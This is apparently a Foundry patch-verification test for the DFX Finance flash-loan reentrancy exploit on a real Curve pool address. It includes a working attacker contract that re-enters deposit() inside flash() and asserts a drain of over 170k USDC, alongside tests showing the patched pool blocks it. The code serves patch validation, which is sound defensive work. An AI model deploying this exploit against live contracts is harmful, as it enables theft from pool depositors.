// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch test for the DFX Finance exploit (Nov 10 2022), XIDR/USDC Curve pool.
//
// Curve.flash() was the only value-moving entry point of the pool without the
// pool's own `nonReentrant` modifier, so the flash callback could re-enter
// deposit() while the borrowed reserves were out and mint LP shares against the
// deflated balances. patch/build-runtime.py compiles the verified Curve source with
// the fix DFX shipped (nonReentrant on flash(), dfx-finance/protocol-v2 commit
// f8fdc14) and writes the runtime this test etches over the pool.

interface IDFXCurvePool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
    function viewDeposit(uint256 _deposit) external view returns (uint256, uint256[] memory);
    function deposit(uint256 _deposit, uint256 _deadline) external returns (uint256, uint256[] memory);
    function withdraw(uint256 _curvesToBurn, uint256 _deadline) external returns (uint256[] memory);
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function owner() external view returns (address);
}

address constant D_XIDR = 0xebF2096E01455108bAdCbAF86cE30b6e5A72aa52;
address constant D_USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant D_WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant D_ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;
address constant D_POOL = 0x46161158b1947D9149E066d6d31AF1283b2d377C;

// The PoC's inline attack (test/DFX_exp.sol), moved into its own contract so it can
// run against both the original and the patched pool.
contract DFXAttacker {
    uint256 public receiption;

    function run() external payable {
        (bool ok,) = D_WETH.call{value: msg.value}("");
        require(ok, "wrap");
        IERC20(D_WETH).approve(D_ROUTER, type(uint256).max);
        IERC20(D_USDC).approve(D_ROUTER, type(uint256).max);
        IERC20(D_USDC).approve(D_POOL, type(uint256).max);
        IERC20(D_XIDR).approve(D_ROUTER, type(uint256).max);
        IERC20(D_XIDR).approve(D_POOL, type(uint256).max);

        _swap(D_WETH, D_USDC, IERC20(D_WETH).balanceOf(address(this)));
        _swap(D_USDC, D_XIDR, IERC20(D_USDC).balanceOf(address(this)) / 2);

        (, uint256[] memory amts) = IDFXCurvePool(D_POOL).viewDeposit(200_000 * 1e18);
        IDFXCurvePool(D_POOL).flash(address(this), amts[0] * 995 / 1000, amts[1] * 995 / 1000, new bytes(1));
        IDFXCurvePool(D_POOL).withdraw(receiption, block.timestamp + 60);
        _swap(D_XIDR, D_USDC, IERC20(D_XIDR).balanceOf(address(this)) / 2);
    }

    function flashCallback(uint256, uint256, bytes calldata) external {
        (receiption,) = IDFXCurvePool(D_POOL).deposit(200_000 * 1e18, block.timestamp + 60);
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn) internal {
        Uni_Router_V3(D_ROUTER).exactInputSingle(
            Uni_Router_V3.ExactInputSingleParams({
                tokenIn: tokenIn,
                tokenOut: tokenOut,
                fee: 500,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
    }
}

// An honest flash borrower: takes USDC and pays it back with the fee.
contract HonestFlashBorrower {
    function borrow(uint256 usdcAmount) external {
        IDFXCurvePool(D_POOL).flash(address(this), 0, usdcAmount, abi.encode(usdcAmount));
    }

    // repays exactly the loan plus the quoted fee (pre-funded with USDC for the fee)
    function flashCallback(uint256 fee0, uint256 fee1, bytes calldata data) external {
        require(msg.sender == D_POOL, "pool only");
        require(fee0 == 0, "no XIDR borrowed");
        uint256 amount = abi.decode(data, (uint256));
        IERC20(D_USDC).transfer(D_POOL, amount + fee1);
    }
}

contract DFXPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x46161158b1947d9149e066d6d31af1283b2d377c.hex";

    IDFXCurvePool pool = IDFXCurvePool(D_POOL);
    IERC20 usdc = IERC20(D_USDC);
    IERC20 xidr = IERC20(D_XIDR);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_941_703);
    }

    function _applyPatch() internal {
        vm.etch(D_POOL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // Control: the original pool is drained.
    function test_vulnerable_flashReentryDrainsPool() public {
        uint256 poolUsdcBefore = usdc.balanceOf(D_POOL);
        DFXAttacker attacker = new DFXAttacker();
        attacker.run{value: 2 ether}();

        uint256 profit = usdc.balanceOf(address(attacker));
        emit log_named_decimal_uint("attacker USDC after the attack", profit, 6);
        emit log_named_decimal_uint("LP shares minted inside flash()", attacker.receiption(), 18);
        emit log_named_decimal_uint("pool USDC before", poolUsdcBefore, 6);
        emit log_named_decimal_uint("pool USDC after", usdc.balanceOf(D_POOL), 6);
        assertGt(profit, 170_000e6, "attacker ends with > 170k USDC from 2 ETH");
        assertLt(usdc.balanceOf(D_POOL), poolUsdcBefore, "pool lost USDC");
    }

    // Same attack, patched pool: deposit() inside the flash callback hits the lock.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolUsdcBefore = usdc.balanceOf(D_POOL);
        uint256 poolXidrBefore = xidr.balanceOf(D_POOL);
        uint256 supplyBefore = pool.totalSupply();

        DFXAttacker attacker = new DFXAttacker();
        vm.expectRevert(bytes("Curve/re-entered"));
        attacker.run{value: 2 ether}();

        assertEq(usdc.balanceOf(D_POOL), poolUsdcBefore, "pool USDC unchanged");
        assertEq(xidr.balanceOf(D_POOL), poolXidrBefore, "pool XIDR unchanged");
        assertEq(pool.totalSupply(), supplyBefore, "no LP shares minted");
        assertEq(usdc.balanceOf(address(attacker)), 0, "attacker gets no USDC");
        emit log_named_decimal_uint("pool USDC after the blocked attack", usdc.balanceOf(D_POOL), 6);
        emit log_named_decimal_uint("LP totalSupply after the blocked attack", pool.totalSupply(), 18);
    }

    // An honest flash loan still works on the patched pool and pays the fee to the owner.
    function test_patched_honestFlashLoanStillWorks() public {
        _applyPatch();
        HonestFlashBorrower borrower = new HonestFlashBorrower();
        deal(D_USDC, address(borrower), 1_000e6); // fee money
        address feeTo = pool.owner();
        uint256 ownerBefore = usdc.balanceOf(feeTo);
        uint256 poolBefore = usdc.balanceOf(D_POOL);

        borrower.borrow(10_000e6);

        uint256 fee = usdc.balanceOf(feeTo) - ownerBefore;
        emit log_named_decimal_uint("flash fee paid to the owner on a 10,000 USDC loan", fee, 6);
        assertGt(fee, 0, "fee paid");
        assertEq(1_000e6 - usdc.balanceOf(address(borrower)), fee, "borrower paid exactly the fee");
        assertEq(usdc.balanceOf(D_POOL), poolBefore, "pool keeps its USDC");
    }

    // Deposit and withdraw still work on the patched pool, also right after a flash
    // loan (the lock is released), and the deposit mints what viewDeposit quotes.
    function test_patched_depositWithdrawStillWork() public {
        _applyPatch();
        HonestFlashBorrower borrower = new HonestFlashBorrower();
        deal(D_USDC, address(borrower), 1_000e6);
        borrower.borrow(10_000e6);

        address lp = makeAddr("honestLP");
        deal(D_USDC, lp, 10_000e6);
        deal(D_XIDR, lp, xidr.balanceOf(D_POOL)); // more than enough
        (uint256 quoted, uint256[] memory amts) = pool.viewDeposit(1_000e18);

        vm.startPrank(lp);
        usdc.approve(D_POOL, type(uint256).max);
        xidr.approve(D_POOL, type(uint256).max);
        uint256 usdcBefore = usdc.balanceOf(lp);
        (uint256 minted,) = pool.deposit(1_000e18, block.timestamp + 60);
        assertEq(minted, quoted, "deposit mints the quoted LP");
        assertEq(pool.balanceOf(lp), minted, "LP balance");
        assertEq(usdcBefore - usdc.balanceOf(lp), amts[1], "USDC pulled as quoted");

        pool.withdraw(minted, block.timestamp + 60);
        vm.stopPrank();
        assertEq(pool.balanceOf(lp), 0, "LP burned");
        emit log_named_decimal_uint("LP minted for a 1,000-numeraire deposit", minted, 18);
        emit log_named_decimal_uint("USDC back after withdraw (of 10,000)", usdc.balanceOf(lp), 6);
        assertApproxEqAbs(usdc.balanceOf(lp), 10_000e6, 2e6, "honest LP gets its USDC back (minus rounding)");
    }
}
